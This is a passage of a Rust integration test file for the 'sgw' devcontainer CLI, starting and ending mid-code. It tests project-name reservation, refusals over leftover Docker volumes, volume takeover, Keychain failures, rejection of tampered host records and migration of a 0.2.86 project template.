            ("FAKE_UNLABELLED", "gateway-data-web"),
        ],
    );
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    // the project's own volume, left from before (its compose project is proj_devcontainer)
    let again = f._tmp.path().join("again/proj");
    std::fs::create_dir_all(&again).unwrap();
    let out = init(
        &again,
        &["--name", "proj-again"],
        &[("FAKE_VOLUMES_EXIST", "1")],
    );
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    // a kept .env is not checked: its name is not init's to write
    let out = init(&twin, &["--force"], &[]);
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
}

/// #776: directory names that differ yet derive the same name are refused too: `My App` after
/// `my-app` made its volumes (their compose projects differ: myapp_devcontainer, my-app_devcontainer),
/// and `顧客 web` after `案件 Web` started on this host (their compose projects are alike).
#[test]
fn init_refuses_a_derived_name_two_directory_names_share() {
    let f = fixture();
    let my_app = f._tmp.path().join("My App");
    let out = sgw(&f, &["init", my_app.to_str().unwrap()])
        .env("FAKE_VOLUMES_EXIST", "1")
        .env("FAKE_SHARED", "gateway-data-my-app")
        .env("FAKE_SHARED_OWNER", "my-app_devcontainer")
        .output()
        .unwrap();
    assert!(!out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains("the name my-app is taken: the volume gateway-data-my-app on this host was made by compose project my-app_devcontainer"),
        "{stderr}"
    );
    // 案件 Web, started on this host
    let first = f._tmp.path().join("案件 Web");
    assert!(sgw(&f, &["init", first.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    fresh_log(&f);
    sgw(&f, &["recreate", "--no-unlock"])
        .current_dir(&first)
        .env("FAKE_WD", first.join(".devcontainer"))
        .output()
        .unwrap();
    assert!(
        log(&f).contains("BASEENV: DEVCONTAINER_ID=web \n"),
        "{}",
        log(&f)
    );
    let second = f._tmp.path().join("顧客 web");
    let out = sgw(&f, &["init", second.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains("the name web is this host's project at"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer").exists());
}

/// #807: a started project whose directory is gone still holds its name while any of its volumes
/// is on the host: init elsewhere is refused, with the volumes left and the command that removes
/// them; docker not answering is refused too. With its volumes gone, the name is free.
#[test]
fn a_started_project_whose_directory_is_gone_holds_its_name_while_its_volumes_are_there() {
    let f = fixture();
    let first = f._tmp.path().join("old/app");
    assert!(sgw(&f, &["init", first.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    fresh_log(&f);
    sgw(&f, &["recreate", "--no-unlock"])
        .current_dir(&first)
        .env("FAKE_WD", first.join(".devcontainer"))
        .output()
        .unwrap();
    assert!(
        log(&f).contains("BASEENV: DEVCONTAINER_ID=app \n"),
        "{}",
        log(&f)
    );
    let held_by = format!(
        "the name app is held by the project this host started at {}",
        first.canonicalize().unwrap().display()
    );
    std::fs::remove_dir_all(&first).unwrap();
    let second = f._tmp.path().join("new/app");
    let init = |envs: &[(&str, &str)]| {
        let mut c = sgw(&f, &["init", second.to_str().unwrap()]);
        for (k, v) in envs {
            c.env(k, v);
        }
        let out = c.output().unwrap();
        (
            out.status.success(),
            String::from_utf8_lossy(&out.stderr).into_owned(),
        )
    };
    // every volume of its still there
    let all = "gateway-data-app sekimore-signing-app sekimore-sidecars-app \
               sekimore-agent-keys-app docker-store-app mise-store-app pnpm-store-app \
               claude-code-config-app claude-code-commandhistory-app gateway-data-app2";
    let (ok, stderr) = init(&[("FAKE_VOLUME_LIST", all)]);
    assert!(!ok, "{stderr}");
    assert!(
        stderr.contains(&held_by) && stderr.contains("--name"),
        "{stderr}"
    );
    for v in [
        "gateway-data-app",
        "sekimore-signing-app",
        "sekimore-sidecars-app",
        "sekimore-agent-keys-app",
        "docker-store-app",
        "mise-store-app",
        "pnpm-store-app",
        "claude-code-config-app",
        "claude-code-commandhistory-app",
    ] {
        assert!(stderr.contains(&format!(" {v}")), "{v}: {stderr}");
    }
    assert!(stderr.contains("docker volume rm "), "{stderr}");
    assert!(!stderr.contains("gateway-data-app2"), "{stderr}");
    assert!(!second.join(".devcontainer").exists());
    // one left: only it is named
    let (ok, stderr) = init(&[("FAKE_VOLUME_LIST", "gateway-data-app other-volume")]);
    assert!(!ok, "{stderr}");
    assert!(
        stderr.contains("(gateway-data-app)")
            && stderr.contains("docker volume rm gateway-data-app\n"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer").exists());
    // docker not answering cannot say they are gone
    let (ok, stderr) = init(&[("FAKE_VOLUMES_UNANSWERED", "1")]);
    assert!(!ok, "{stderr}");
    assert!(
        stderr.contains(&held_by)
            && stderr.contains("docker did not answer whether its volumes are still here"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer").exists());
    // its volumes removed: the name is free
    let (ok, stderr) = init(&[("FAKE_VOLUME_LIST", "other-volume gateway-data-app2")]);
    assert!(ok, "{stderr}");
    assert!(std::fs::read_to_string(second.join(".devcontainer/.env"))
        .unwrap()
        .contains("DEVCONTAINER_ID=app\n"));
}

/// #807 review: volumes named after the name are refused whatever the records say (a started
/// project's record deleted, its directory still there and of the same compose project name);
/// `--reuse-volumes` takes them over, asked on a terminal, off one only with `--yes`, and records
/// the name as a started project's. A first start leaves no reservation in the record, and an
/// init that fails holds no name.
#[test]
fn volumes_named_after_the_name_are_refused_unless_taken_over() {
    let f = fixture();
    let first = f._tmp.path().join("one/app");
    assert!(sgw(&f, &["init", first.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    assert!(std::fs::read_to_string(record_file_of(&f, &first))
        .unwrap()
        .contains("\"reserved_id\": \"app\""));
    fresh_log(&f);
    sgw(&f, &["recreate", "--no-unlock"])
        .current_dir(&first)
        .env("FAKE_WD", first.join(".devcontainer"))
        .output()
        .unwrap();
    assert!(
        log(&f).contains("BASEENV: DEVCONTAINER_ID=app \n"),
        "{}",
        log(&f)
    );
    // started: the record is of the shape it was before #807
    let rec = std::fs::read_to_string(record_file_of(&f, &first)).unwrap();
    assert!(
        rec.contains("\"devcontainer_id\": \"app\"") && !rec.contains("reserved_id"),
        "{rec}"
    );
    // its record gone: the volumes still say the name is taken
    std::fs::remove_file(record_file_of(&f, &first)).unwrap();
    let vols = "gateway-data-app docker-store-app";
    let second = f._tmp.path().join("two/app");
    let run = |extra: &[&str], envs: &[(&str, &str)]| {
        let mut c = sgw(&f, &["init"]);
        c.args(extra).arg(second.to_str().unwrap());
        for (k, v) in envs {
            c.env(k, v);
        }
        c
    };
    let out = run(&[], &[("FAKE_VOLUME_LIST", vols)]).output().unwrap();
    let (stdout, stderr) = text(&out);
    assert!(!out.status.success(), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            "the name app is taken: volumes named by it are on this host (docker-store-app, gateway-data-app)"
        ) && stderr.contains("--name")
            && stderr.contains("--reuse-volumes")
            && stderr.contains("docker volume rm docker-store-app gateway-data-app"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer").exists());
    assert!(!record_file_of(&f, &second).exists());
    // asked for, off a terminal: refused, nothing written
    let out = run(&["--reuse-volumes"], &[("FAKE_VOLUME_LIST", vols)])
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(!out.status.success(), "{stdout}{stderr}");
    assert!(
        stderr.contains("not on a terminal, so nothing was asked") && stderr.contains("--yes"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer").exists());
    // --yes alone is not a way round it
    let out = run(&["--yes"], &[("FAKE_VOLUME_LIST", vols)])
        .output()
        .unwrap();
    assert!(!out.status.success());
    assert!(!second.join(".devcontainer").exists());
    // docker not answering: nothing can be told, so nothing is written (dev can make it so)
    let out = run(&[], &[("FAKE_VOLUMES_UNANSWERED", "1")])
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(!out.status.success(), "{stdout}{stderr}");
    assert!(
        stderr.contains("docker did not answer, so whether volumes named app are on this host")
            && stderr.contains("Start Docker and run sgw init again"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer").exists());
    // declined on a terminal, each volume shown with the compose project that made it
    let (shown, stderr, code) = in_terminal(
        run(
            &["--reuse-volumes"],
            &[("FAKE_VOLUME_LIST", vols), ("FAKE_VOLUMES_EXIST", "1")],
        ),
        "n\n",
    );
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(
        shown.contains("takes over the volumes on this host"),
        "{shown}"
    );
    assert!(
        shown.contains("  gateway-data-app (made by compose project proj_devcontainer)"),
        "{shown}"
    );
    assert!(
        stderr.contains("not taken over: init wrote nothing"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer").exists());
    // taken over on a terminal: recorded as a started project's
    let (shown, stderr, code) = in_terminal(
        run(&["--reuse-volumes"], &[("FAKE_VOLUME_LIST", vols)]),
        "y\n",
    );
    assert_eq!(code, Some(0), "{shown}{stderr}");
    assert!(shown.contains("volumes taken over"), "{shown}");
    assert!(std::fs::read_to_string(second.join(".devcontainer/.env"))
        .unwrap()
        .contains("DEVCONTAINER_ID=app\n"));
    let rec = std::fs::read_to_string(record_file_of(&f, &second)).unwrap();
    assert!(
        rec.contains("\"devcontainer_id\": \"app\"") && !rec.contains("reserved_id"),
        "{rec}"
    );
    // so a third directory is refused it by the record, volumes or not
    let third = f._tmp.path().join("three/app");
    let out = sgw(&f, &["init", third.to_str().unwrap()])
        .output()
        .unwrap();
    let stderr = text(&out).1;
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains(&format!(
            "the name app is this host's project at {}",
            second.canonicalize().unwrap().display()
        )),
        "{stderr}"
    );
    // off a terminal with --yes
    let other = f._tmp.path().join("other");
    let out = sgw(
        &f,
        &[
            "init",
            "--name",
            "app2",
            "--reuse-volumes",
            "--yes",
            other.to_str().unwrap(),
        ],
    )
    .env("FAKE_VOLUME_LIST", "gateway-data-app2")
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(stdout.contains("volumes taken over"), "{stdout}");
    assert!(std::fs::read_to_string(record_file_of(&f, &other))
        .unwrap()
        .contains("\"devcontainer_id\": \"app2\""));

    // an init that fails after the check holds no name: sgw's files there, no --force
    let failing = f._tmp.path().join("four/web");
    std::fs::create_dir_all(failing.join(".devcontainer")).unwrap();
    std::fs::write(failing.join(".devcontainer/devcontainer.json"), "{}").unwrap();
    let out = sgw(&f, &["init", failing.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!out.status.success(), "{}", text(&out).1);
    assert!(!failing.join(".devcontainer/.env").exists());
    let out = sgw(
        &f,
        &["init", f._tmp.path().join("five/web").to_str().unwrap()],
    )
    .output()
    .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
}

/// #811: with the key in the Keychain and the Keychain not answering, `sgw init` in a new
/// directory stops before it writes anything: it cannot check whether another project holds the
/// name. A Keychain that answers only later in the run does not let the name through either. A
/// host with no key yet is not an error.
#[cfg(feature = "test-hooks")]
#[test]
fn init_with_a_keychain_that_does_not_answer_writes_nothing() {
    let f = fixture();
    let (item, _) = keychain(&f);
    let init = |dir: &Path, envs: &[(&str, &str)]| {
        let mut c = sgw(&f, &["init", dir.to_str().unwrap()]);
        in_keychain(&mut c);
        for (k, v) in envs {
            c.env(k, v);
        }
        c.output().unwrap()
    };
    // a host with no key yet: init makes it
    let first = f._tmp.path().join("one/app");
    let out = init(&first, &[]);
    assert!(out.status.success(), "{}", text(&out).1);
    assert!(item.exists());
    let second = f._tmp.path().join("two/app");
    // the Keychain answers only after the name check would have run: still nothing written, not
    // .env with the name `one/app` holds
    let once = f._tmp.path().join("locked-once");
    let out = init(
        &second,
        &[("FAKE_KEYCHAIN_LOCKED_ONCE", once.to_str().unwrap())],
    );
    let stderr = text(&out).1;
    assert!(once.exists());
    assert!(!second.join(".devcontainer/.env").exists(), "{stderr}");
    assert!(!record_file_of_new(&f, &second).exists());
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains("init wrote nothing")
            && stderr.contains("User interaction is not allowed."),
        "{stderr}"
    );
    // locked: nothing written, and the Keychain's words
    let out = init(&second, &[("FAKE_KEYCHAIN_LOCKED", "1")]);
    let stderr = text(&out).1;
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains("this host's key could not be read, so whether another project on this host has the name cannot be told: init wrote nothing")
            && stderr.contains("User interaction is not allowed."),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer/.env").exists());
    assert!(!record_file_of_new(&f, &second).exists());
    // answering, the name is refused as another project's
    let out = init(&second, &[]);
    let stderr = text(&out).1;
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains("the name app is this host's project at"),
        "{stderr}"
    );
    assert!(!second.join(".devcontainer/.env").exists());
}

/// #812 with #818: on macOS (the records counted in the Keychain) the first start's check reads
/// the other projects' records and this one's as on Linux: another's name is refused with
/// nothing saved, this directory's own is recorded, and its record is still believed after.
#[cfg(feature = "test-hooks")]
#[test]
fn a_first_start_with_counted_records_is_refused_another_projects_name() {
    let f = fixture();
    keychain(&f);
    let run = |dir: &Path, args: &[&str]| {
        let mut c = sgw(&f, args);
        in_keychain(&mut c)
            .current_dir(dir)
            .env("FAKE_WD", dir.join(".devcontainer"));
        let out = c.output().unwrap();
        let (o, e) = text(&out);
        (out.status.success(), format!("{o}{e}"))
    };
    let a = f._tmp.path().join("k/web");
    let b = f._tmp.path().join("k/site");
    for d in [&a, &b] {
        let (ok, said) = run(f._tmp.path(), &["init", d.to_str().unwrap()]);
        assert!(ok, "{said}");
    }
    std::fs::write(b.join(".devcontainer/.env"), "DEVCONTAINER_ID=web\n").unwrap();
    let rec_b = record_file_of(&f, &b);
    let before = std::fs::read_to_string(&rec_b).unwrap();
    fresh_log(&f);
    let (ok, said) = run(&b, &["recreate", "--no-unlock"]);
    assert!(!ok, "{said}");
    assert!(
        said.contains("DEVCONTAINER_ID web in .devcontainer/.env is this host's project at"),
        "{said}"
    );
    assert!(!log(&f).contains(" up -d"));
    assert_eq!(std::fs::read_to_string(&rec_b).unwrap(), before);
    let (ok, said) = run(&a, &["recreate", "--no-unlock"]);
    assert!(ok, "{said}");
    assert!(std::fs::read_to_string(record_file_of(&f, &a))
        .unwrap()
        .contains("\"devcontainer_id\": \"web\""));
    // the record saved at the start is the newest the Keychain counted: believed
    let (_, said) = run(&a, &["check"]);
    assert!(
        !said.contains("this host's record of the project") && !said.contains("sgw has no record"),
        "{said}"
    );
    // and b, refused, saved nothing: its reservation is still the newest counted
    let (_, said) = run(&b, &["check"]);
    assert!(
        !said.contains("this host's record of the project"),
        "{said}"
    );
}

/// The record file `record_file_of` names, for a directory that may not be there.
fn record_file_of_new(f: &Fixture, root: &Path) -> PathBuf {
    std::fs::create_dir_all(root).unwrap();
    record_file_of(f, root)
}

/// #812: a project's first start records `.env`'s DEVCONTAINER_ID only when no other project on
/// the host holds it, and no volumes named after it are here unless the name is the one
/// `sgw init` held for this directory. Refused, nothing is recorded and compose does not act;
/// `sgw init --reuse-volumes` over the kept .env takes the volumes over.
#[test]
fn a_first_start_is_refused_a_name_another_project_holds_or_whose_volumes_are_here() {
    let f = fixture();
    let start = |dir: &Path, envs: &[(&str, &str)]| {
        fresh_log(&f);
        let mut c = sgw(&f, &["recreate", "--no-unlock"]);
        c.current_dir(dir).env("FAKE_WD", dir.join(".devcontainer"));
        for (k, v) in envs {
            c.env(k, v);
        }
        let out = c.output().unwrap();
        let (stdout, stderr) = text(&out);
        (out.status.success(), format!("{stdout}{stderr}"), log(&f))
    };
    let set_env = |dir: &Path, id: &str| {
        std::fs::write(
            dir.join(".devcontainer/.env"),
            format!("DEVCONTAINER_ID={id}\n"),
        )
        .unwrap()
    };
    let record = |dir: &Path| std::fs::read_to_string(record_file_of(&f, dir)).unwrap();
    for d in ["a/web", "b/site", "c/shop"] {
        let out = sgw(&f, &["init", f._tmp.path().join(d).to_str().unwrap()])
            .output()
            .unwrap();
        assert!(out.status.success(), "{}", text(&out).1);
    }
    let a = f._tmp.path().join("a/web").canonicalize().unwrap();
    let b = f._tmp.path().join("b/site").canonicalize().unwrap();
    let c = f._tmp.path().join("c/shop").canonicalize().unwrap();

    // b's .env given a's name, which a holds by its reservation: refused, nothing recorded
    set_env(&b, "web");
    let (ok, said, log) = start(&b, &[]);
    assert!(!ok, "{said}");
    assert!(
        said.contains(&format!(
            "DEVCONTAINER_ID web in .devcontainer/.env is this host's project at {}",
            a.display()
        )) && said.contains("It was not recorded as this project's")
            && said.contains("then run sgw recreate"),
        "{said}"
    );
    assert!(!log.contains(" up -d"), "{log}");
    let rec = record(&b);
    assert!(
        rec.contains("\"reserved_id\": \"site\"") && !rec.contains("\"devcontainer_id\": \""),
        "{rec}"
    );

    // a's first start with its own reserved name passes, its volumes there or not
    let (ok, said, log) = start(
        &a,
        &[("FAKE_VOLUME_LIST", "gateway-data-web docker-store-web")],
    );
    assert!(ok, "{said}");
    assert!(log.contains("BASEENV: DEVCONTAINER_ID=web \n"), "{log}");
    let rec = record(&a);
    assert!(
        rec.contains("\"devcontainer_id\": \"web\"") && !rec.contains("reserved_id"),
        "{rec}"
    );
    // and once started, a holds it by the id it was started with
    let (ok, said, _) = start(&b, &[]);
    assert!(!ok && said.contains("is this host's project at"), "{said}");

    // c's .env given a name no record holds, whose volumes are here: refused
    set_env(&c, "orphan");
    let vols = "gateway-data-orphan docker-store-orphan";
    let (ok, said, log) = start(&c, &[("FAKE_VOLUME_LIST", vols)]);
    assert!(!ok, "{said}");
    assert!(
        said.contains("this host has no record that DEVCONTAINER_ID orphan in .devcontainer/.env is this project's (sgw init did not hold it for this directory), and volumes named by it are on this host (docker-store-orphan, gateway-data-orphan)")
            && said.contains("sgw init --reuse-volumes")
            && said.contains("docker volume rm docker-store-orphan gateway-data-orphan"),
        "{said}"
    );
    assert!(!log.contains(" up -d"), "{log}");
    assert!(!record(&c).contains("\"devcontainer_id\": \""));
    // docker not answering cannot tell: refused too
    let (ok, said, log) = start(&c, &[("FAKE_VOLUMES_UNANSWERED", "1")]);
    assert!(!ok, "{said}");
    assert!(
        said.contains("docker did not answer, so whether the volumes named orphan"),
        "{said}"
    );
    assert!(!log.contains(" up -d"), "{log}");
    // the remedy: taken over with init --reuse-volumes, the kept .env and the rest untouched
    let compose_before =
        std::fs::read_to_string(c.join(".devcontainer/docker-compose.yml")).unwrap();
    let out = sgw(
        &f,
        &["init", "--reuse-volumes", "--yes", c.to_str().unwrap()],
    )
    .env("FAKE_VOLUME_LIST", vols)
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(stdout.contains("volumes taken over"), "{stdout}");
    // neither the name init held here (shop) nor the one it gives: said in the prompt
    assert!(
        stdout.contains("orphan is neither the name sgw init held for this directory nor the one it gives it: it was written into .devcontainer/.env by hand"),
        "{stdout}"
    );
    assert_eq!(
        std::fs::read_to_string(c.join(".devcontainer/.env")).unwrap(),
        "DEVCONTAINER_ID=orphan\n"
    );
    assert_eq!(
        std::fs::read_to_string(c.join(".devcontainer/docker-compose.yml")).unwrap(),
        compose_before
    );
    let rec = record(&c);
    assert!(
        rec.contains("\"devcontainer_id\": \"orphan\"") && !rec.contains("reserved_id"),
        "{rec}"
    );
    let (ok, said, log) = start(&c, &[("FAKE_VOLUME_LIST", vols)]);
    assert!(ok, "{said}");
    assert!(log.contains("BASEENV: DEVCONTAINER_ID=orphan \n"), "{log}");
    // init --reuse-volumes does not take a name another project holds
    set_env(&b, "web");
    let out = sgw(
        &f,
        &["init", "--reuse-volumes", "--yes", b.to_str().unwrap()],
    )
    .env("FAKE_VOLUME_LIST", "gateway-data-web")
    .output()
    .unwrap();
    let stderr = text(&out).1;
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains("the name web is this host's project at"),
        "{stderr}"
    );
    assert!(!record(&b).contains("\"devcontainer_id\": \""));

    // a name of b's own, volumes or not made yet: recorded
    set_env(&b, "site-two");
    let (ok, said, log) = start(&b, &[]);
    assert!(ok, "{said}");
    assert!(
        log.contains("BASEENV: DEVCONTAINER_ID=site-two \n"),
        "{log}"
    );

    // a project of the samples' old name, never recorded here, its volumes here: refused at its
    // first start, and taken over by init --reuse-volumes, which --name does not change
    let d = f._tmp.path().join("d/old");
    let out = sgw(&f, &["init", d.to_str().unwrap()]).output().unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    set_env(&d, "sgw-sample");
    let vols = "gateway-data-sgw-sample";
    let (ok, said, _) = start(&d, &[("FAKE_VOLUME_LIST", vols)]);
    assert!(!ok && said.contains("sgw init --reuse-volumes"), "{said}");
    let out = sgw(
        &f,
        &[
            "init",
            "--reuse-volumes",
            "--yes",
            "--name",
            "other",
            d.to_str().unwrap(),
        ],
    )
    .env("FAKE_VOLUME_LIST", vols)
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(stderr.contains("--name other was not applied"), "{stderr}");
    assert!(record(&d).contains("\"devcontainer_id\": \"sgw-sample\""));
    let (ok, said, _) = start(&d, &[("FAKE_VOLUME_LIST", vols)]);
    assert!(ok, "{said}");
}

/// The file the host's record of the project at `root` is kept in.
fn record_file_of(f: &Fixture, root: &Path) -> PathBuf {
    let root = root.canonicalize().unwrap().display().to_string();
    let id = sha256_hex(&format!("{root}\n"));
    f._tmp
        .path()
        .join("host-config/sgw/projects")
        .join(format!("{}.json", &id[..32]))
}

/// #807: `sgw init` holds the name it writes for its directory in the host's record, so a second
/// directory of the same name is refused it before either project has started; a directory that
/// is gone holds nothing; a record not signed by this host's key is not believed, and init does
/// not write over its own.
#[test]
fn init_reserves_the_name_for_its_directory_until_the_directory_is_gone() {
    let f = fixture();
    let init = |dir: &Path, extra: &[&str]| {
        let mut args = vec!["init"];
        args.extend(extra);
        args.push(dir.to_str().unwrap());
        let out = sgw(&f, &args).output().unwrap();
        (
            out.status.success(),
            String::from_utf8_lossy(&out.stderr).into_owned(),
        )
    };
    let ok = |dir: &Path, extra: &[&str]| {
        let (ok, stderr) = init(dir, extra);
        assert!(ok, "init {} {extra:?}: {stderr}", dir.display());
    };
    let refused = |dir: &Path, extra: &[&str], name: &str, other: &Path| {
        let (ok, stderr) = init(dir, extra);
        assert!(!ok, "init {} {extra:?} was not refused", dir.display());
        assert!(
            stderr.contains(&format!(
                "the name {name} is this host's project at {}",
                other.canonicalize().unwrap().display()
            )) && stderr.contains("--name"),
            "{stderr}"
        );
        assert!(!dir.join(".devcontainer").exists());
    };
    let env_of = |dir: &Path| std::fs::read_to_string(dir.join(".devcontainer/.env")).unwrap();

    // two directories named app, neither started
    let a = f._tmp.path().join("projects/a/app");
    let b = f._tmp.path().join("projects/app");
    ok(&a, &[]);
    refused(&b, &[], "app", &a);
    // a name given with --name is held as well
    ok(&b, &["--name", "app-b"]);
    assert!(env_of(&b).contains("DEVCONTAINER_ID=app-b\n"));
    let c = f._tmp.path().join("projects/c");
    refused(&c, &["--name", "app-b"], "app-b", &b);
    // the directory itself may be given its name again, and init --force before the first start
    // may give it another (the old one is free then)
    ok(&b, &["--force"]);
    std::fs::remove_file(b.join(".devcontainer/.env")).unwrap();
    ok(&b, &["--force", "--name", "app-b2"]);
    assert!(env_of(&b).contains("DEVCONTAINER_ID=app-b2\n"));
    // the refused one held nothing: c, still there, does not hold app-b
    ok(&f._tmp.path().join("projects/d"), &["--name", "app-b"]);

    // the first directory gone: its name is free
    std::fs::remove_dir_all(&a).unwrap();
    ok(&b.parent().unwrap().join("e/app"), &[]);

    // a started project holds the id it was started with, not the one init reserved
    ok(&f.project, &["--force"]);
    std::fs::write(
        f.project.join(".devcontainer/.env"),
        "DEVCONTAINER_ID=proj-started\n",
    )
    .unwrap();
    fresh_log(&f);
    sgw(&f, &["recreate", "--no-unlock"]).output().unwrap();
    assert!(
        log(&f).contains("BASEENV: DEVCONTAINER_ID=proj-started \n"),
        "{}",
        log(&f)
    );
    ok(&f._tmp.path().join("elsewhere/proj"), &[]);
    refused(
        &f._tmp.path().join("other"),
        &["--name", "proj-started"],
        "proj-started",
        &f.project,
    );

    // another directory's record not signed by this host's key is not believed
    let g = f._tmp.path().join("projects/g/web");
    ok(&g, &[]);
    let rec = record_file_of(&f, &g);
    let text = std::fs::read_to_string(&rec).unwrap();
    assert!(text.contains("\"reserved_id\": \"web\""), "{text}");
    std::fs::write(&rec, text.replace("\"mac\": \"", "\"mac\": \"0")).unwrap();
    ok(&f._tmp.path().join("projects/web"), &[]);
    // and init does not write over this directory's own: it may have held the started id
    std::fs::remove_file(g.join(".devcontainer/.env")).unwrap();
    let (ok_g, stderr) = init(&g, &["--force"]);
    assert!(!ok_g);
    assert!(
        stderr.contains(&format!(
            "this host's record of the project ({}) is not one sgw signed",
            rec.display()
        )) && stderr.contains("init wrote nothing"),
        "{stderr}"
    );
    assert!(!g.join(".devcontainer/.env").exists());
    assert!(std::fs::read_to_string(&rec)
        .unwrap()
        .contains("\"mac\": \"0"));
    // removed, as the message says: init runs again
    std::fs::remove_file(&rec).unwrap();
    ok(&g, &["--force", "--name", "web-g"]);
}

// ---- #888: a 0.2 project's edits read against the 0.2 template it was given -------------------

/// The project template as v0.2.86 shipped it, byte for byte (tests/fixtures/project-0.2.86).
const FIXTURE_0286: &str = concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/project-0.2.86");

/// A project 0.2.86's `sgw init` wrote: its ten files, `.env`, and sgw.toml as 0.2.86 renders
/// it (one `version`, the sha of each file as written). No record on this host: 0.2 kept none.
fn project_0286(f: &Fixture) {
    use std::os::unix::fs::PermissionsExt;
    let dc = f.project.join(".devcontainer");
    std::fs::remove_dir_all(&dc).unwrap();
    let mut shas = Vec::new();
    let mut dirs = vec![PathBuf::from(FIXTURE_0286)];
    while let Some(d) = dirs.pop() {
        for e in std::fs::read_dir(&d).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                dirs.push(p);
                continue;
            }
            let rel = p
                .strip_prefix(FIXTURE_0286)
                .unwrap()
                .to_str()
                .unwrap()
                .to_string();
            let text = std::fs::read_to_string(&p).unwrap();
            let to = f.project.join(&rel);
            std::fs::create_dir_all(to.parent().unwrap()).unwrap();
            std::fs::write(&to, &text).unwrap();
            let mode = if rel.ends_with(".sh") { 0o755 } else { 0o644 };
            std::fs::set_permissions(&to, std::fs::Permissions::from_mode(mode)).unwrap();
            shas.push(format!("\"{rel}\" = \"{}\"\n", sha(&text)));
        }
    }
    assert_eq!(shas.len(), 10, "{shas:?}");
    shas.sort();
    std::fs::write(dc.join(".env"), "DEVCONTAINER_ID=sample\n").unwrap();
    std::fs::write(
        f.project.join("sgw.toml"),
        format!(
            "# Written by sgw init and sgw update: the sha256 of each template file as sgw wrote it, so\n\
             # update can tell a file you edited from one a new version changes. Do not edit.\n\
             version = \"0.2.86\"\n\n[files]\n{}",
            shas.concat()
        ),
    )
    .unwrap();
}

/// `path` in the project with `from` made `to`.
fn edit_file(f: &Fixture, path: &str, from: &str, to: &str) {
    let p = f.project.join(path);
    let text = std::fs::read_to_string(&p).unwrap();
    assert!(text.contains(from), "{path}: {from}");
    std::fs::write(&p, text.replacen(from, to, 1)).unwrap();
}

/// A 0.2.86 project with the edits a project makes: the gateway's port, an env_file, a mount and
/// two variables of dev's, the gateway volume's name, the Dockerfile and the devcontainer name.
fn project_0286_edited(f: &Fixture) {
    project_0286(f);
    let compose = ".devcontainer/docker-compose.yml";
    edit_file(f, compose, "\"8080:8080\"", "\"127.0.0.1:8090:8080\"");
    edit_file(
        f,
        compose,
        "    env_file:\n      - .env\n",
        "    env_file:\n      - .env\n      - .env.example\n",
    );
    edit_file(
        f,
        compose,
        "      - ..:/workspace:cached\n",
        "      - ..:/workspace:cached\n      - ../.devcontainer/.aws/:/home/vscode/.aws/\n",
    );
    edit_file(
        f,
        compose,
        "      - NODE_OPTIONS=--max-old-space-size=4096\n",
        "      - NODE_OPTIONS=--max-old-space-size=4096\n      - CLAUDE_CODE_USE_BEDROCK=1\n      - AWS_REGION=us-east-1\n",
    );
    edit_file(
        f,
        compose,
        "    name: gateway-data-${DEVCONTAINER_ID}\n",
        "    name: gateway-data-example-${DEVCONTAINER_ID}\n",
    );
    edit_file(
        f,
        ".devcontainer/Dockerfile",
        "FROM ghcr.io/amakata/sgw-devcontainer-base:0.2.86\n",
        "FROM ghcr.io/amakata/sgw-devcontainer-base:0.2.86\nRUN echo example > /etc/example\n",
    );
    edit_file(
        f,
        ".devcontainer/devcontainer.json",
        "\"sgw-sample | Secure Dev Environment\"",
        "\"example | Dev\"",
    );
    let dc = f.project.join(".devcontainer");
    std::fs::write(dc.join(".env.example"), "EXAMPLE=1\n").unwrap();
    std::fs::create_dir_all(dc.join(".aws")).unwrap();
}

/// #888: each edit of a 0.2.86 project is told from sgw's by 0.2.86's template: what only the
/// project changed moves, what sgw changed too is a conflict to take, and with both taken
/// `--apply` moves everything, the Dockerfile included; the real Compose then has the project's
/// settings over this version's files.
#[test]
fn migrate_reads_a_0_2_project_against_the_0_2_template_it_was_given() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    project_0286_edited(&f);
    let dc = f.project.join(".devcontainer");
    let (code, stdout, stderr) = real_cmd(&f, &docker, &["update", "--migrate"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    println!("{stdout}");
    for want in [
        "      services.dev.env_file: added — moved\n",
        "      ⚠ services.dev.volumes./home/vscode/.aws: added — moved\n",
        "      services.dev.environment.CLAUDE_CODE_USE_BEDROCK: added — moved\n",
        "      services.dev.environment.AWS_REGION: added — moved\n",
